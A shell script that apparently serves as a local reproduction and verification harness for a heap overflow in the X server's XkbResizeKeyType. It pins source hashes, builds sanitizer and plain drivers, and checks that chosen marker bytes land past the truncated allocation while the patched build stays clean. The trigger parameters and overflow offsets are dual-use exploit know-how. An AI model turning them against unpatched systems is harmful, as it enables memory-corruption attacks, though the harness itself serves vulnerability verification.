#!/bin/sh
# Replayable harness for CVE-2026-93518: XkbResizeKeyType size_syms truncation.
# All inputs are local; no network target, no live X server.
set -u
D=$(dirname "$0")
cd "$D" || exit 1
mkdir -p evidence
P=0
F=0
pass() { printf 'PASS %s\n' "$1"; P=$((P + 1)); }
fail() { printf 'FAIL %s\n' "$1"; F=$((F + 1)); }
has() { grep -q -- "$2" "$1"; }
sha() { sha256sum "$1" | cut -d' ' -f1; }

V=../src/pinned
VULN=$V/XKBMAlloc-21.1.24.c
FIX=$V/XKBMAlloc-21.1.25.c
HDR=$V/xkbstr-21.1.24.h
HDRF=$V/xkbstr-21.1.25.h
PATCH=$V/89101a6c6618.patch
CONST=$V/XKB.h

# --- source pins -----------------------------------------------------------
[ "$(sha "$VULN")" = 109619b5c6911cc89107cf65cfd201409500bc5e249e3e3fcb5042c7f34354ec ] && pass pin-vuln-12124 || fail pin-vuln-12124
[ "$(sha "$FIX")" = 5a4164f2c50878b0a504bc84da0dc03152c0b705343653472a14c3feabb62fa4 ] && pass pin-fixed-12125 || fail pin-fixed-12125
[ "$(sha "$HDR")" = 4dce49e2971615385655841f7312bf31c56b62b423826f62274c9cc238baf6a4 ] && pass pin-hdr-12124 || fail pin-hdr-12124
[ "$(sha "$HDRF")" = 74805f13f671025a231792abb07546c7f0efe250aee535362e4586d0e1eda6a3 ] && pass pin-hdr-12125 || fail pin-hdr-12125
[ "$(sha "$PATCH")" = 6396ce4190e49a762e62d132463bf786650b5b817f92bae179a475ef274d33db ] && pass pin-fix-patch || fail pin-fix-patch
[ "$(sha "$CONST")" = fe1ad789175ca423f5ba8a9797853b076d9fe887c93912ec59dd371ea8ab78bd ] && pass pin-xkb-constants || fail pin-xkb-constants
[ "$(sha fn-vuln.inc)" = cee56ac4579ccaeca839e60714ba15b104d4b9ca72fa53a10d0f06bebfacd76b ] && pass pin-vuln-slice || fail pin-vuln-slice
[ "$(sha fn-fixed.inc)" = 98d708f5e9e79d70a99100ad60505e74df271b84bedfaf8be1aebf58fb17108a ] && pass pin-fixed-slice || fail pin-fixed-slice
[ "$(sed -n '267,468p' "$VULN" | sha256sum | cut -d' ' -f1)" = "$(sha fn-vuln.inc)" ] && pass verbatim-vuln-sink || fail verbatim-vuln-sink
[ "$(sed -n '267,469p' "$FIX" | sha256sum | cut -d' ' -f1)" = "$(sha fn-fixed.inc)" ] && pass verbatim-fixed-sink || fail verbatim-fixed-sink

# --- builds ---------------------------------------------------------------
CFLAGS='-g -O0 -fno-omit-frame-pointer'
WRAP='-Wl,--wrap=calloc,--wrap=free'
gcc $CFLAGS -o driver-plain driver.c 2>evidence/build-plain.log && pass build-gcc-plain || fail build-gcc-plain
gcc $CFLAGS -fsanitize=address -o driver-asan driver.c 2>evidence/build-asan.log && pass build-gcc-asan || fail build-gcc-asan
gcc $CFLAGS -DFIXED -fsanitize=address -o driver-fixed driver.c 2>>evidence/build-asan.log && pass build-gcc-fixed || fail build-gcc-fixed
clang $CFLAGS -fsanitize=address -o driver-clang-asan driver.c 2>evidence/build-clang.log && pass build-clang-asan || fail build-clang-asan
gcc -g3 -O0 -DWRAP_ARENA $WRAP -o marker driver.c 2>>evidence/build-plain.log && pass build-gcc-marker || fail build-gcc-marker
gcc -g3 -O0 -DFIXED -DWRAP_ARENA $WRAP -o marker-fixed driver.c 2>>evidence/build-plain.log && pass build-gcc-marker-fixed || fail build-gcc-marker-fixed

# --- chosen bytes beyond the truncated allocation -------------------------
./marker 248 63 0x41414141 >evidence/plain-attack-41.out 2>&1
has evidence/plain-attack-41.out 'RC=0 SIZE_SYMS=28209 NUM_SYMS=62497' && has evidence/plain-attack-41.out 'ALLOC=225672 FULL=225672 FIRST_CHOSEN_OFF=225800 CHOSEN_WORDS=2' && has evidence/plain-attack-41.out 'FIRST=0x41414141 EXPECT=0x41414141 MATCH=YES' && has evidence/plain-attack-41.out 'OFFSET=225800 OVERFLOW_START=225672 GAP=128 CHOSEN_LEN=16' && pass plain-attack-chosen-41 || fail plain-attack-chosen-41
./marker 248 63 0x51515151 >evidence/plain-attack-51.out 2>&1
has evidence/plain-attack-51.out 'FIRST=0x51515151 EXPECT=0x51515151 MATCH=YES' && pass plain-attack-chosen-51 || fail plain-attack-chosen-51
./marker 248 3 0x41414141 >evidence/plain-safe.out 2>&1
has evidence/plain-safe.out 'RC=0 SIZE_SYMS=4465 NUM_SYMS=2977' && has evidence/plain-safe.out 'MATCH=NO' && pass plain-safe-no-truncation || fail plain-safe-no-truncation
./marker-fixed 248 63 0x41414141 >evidence/fixed-attack.out 2>&1
has evidence/fixed-attack.out 'RC=0 SIZE_SYMS=93745 NUM_SYMS=62497' && has evidence/fixed-attack.out 'FIRST_CHOSEN_OFF=-1 CHOSEN_WORDS=0' && has evidence/fixed-attack.out 'MATCH=NO' && pass fixed-no-overflow || fail fixed-no-overflow

# --- ASan: true store, two compilers; safe and fixed clean -----------------
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan 248 63 0x41414141 >evidence/asan-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-attack.out 'heap-buffer-overflow' && has evidence/asan-attack.out 'WRITE of size 16' && has evidence/asan-attack.out 'fn-vuln.inc:138' && has evidence/asan-attack.out '225672-byte region' && pass asan-gcc-attack || fail asan-gcc-attack
env ASAN_OPTIONS=detect_leaks=0 ./driver-clang-asan 248 63 0x41414141 >evidence/asan-clang-attack.out 2>&1
[ $? -ne 0 ] && has evidence/asan-clang-attack.out 'heap-buffer-overflow' && has evidence/asan-clang-attack.out 'WRITE of size 16' && has evidence/asan-clang-attack.out 'fn-vuln.inc:138' && pass asan-clang-attack || fail asan-clang-attack
env ASAN_OPTIONS=detect_leaks=0 ./driver-asan 248 3 0x41414141 >evidence/asan-safe.out 2>&1
[ $? -eq 0 ] && ! has evidence/asan-safe.out 'AddressSanitizer' && pass asan-safe-clean || fail asan-safe-clean
env ASAN_OPTIONS=detect_leaks=0 ./driver-fixed 248 63 0x41414141 >evidence/fixed-asan-attack.out 2>&1
[ $? -eq 0 ] && ! has evidence/fixed-asan-attack.out 'AddressSanitizer' && has evidence/fixed-asan-attack.out 'SIZE_SYMS=93745' && pass fixed-asan-clean || fail fixed-asan-clean
# --- GDB: sink state at the first out-of-bounds memcpy --------------------
if command -v gdb >/dev/null 2>&1; then
    gdb -q -batch -x gdb-chosen.cmd ./marker >evidence/gdb-chosen.out 2>&1
    has evidence/gdb-chosen.out '$1 = 28225' && has evidence/gdb-chosen.out '$2 = 28209' && has evidence/gdb-chosen.out '$3 = 63' && pass gdb-chosen-offset || fail gdb-chosen-offset
else
    fail gdb-chosen-offset
fi

printf 'RUN_ALL_OK %d PASS / %d FAIL\n' "$P" "$F"
[ "$F" -eq 0 ]
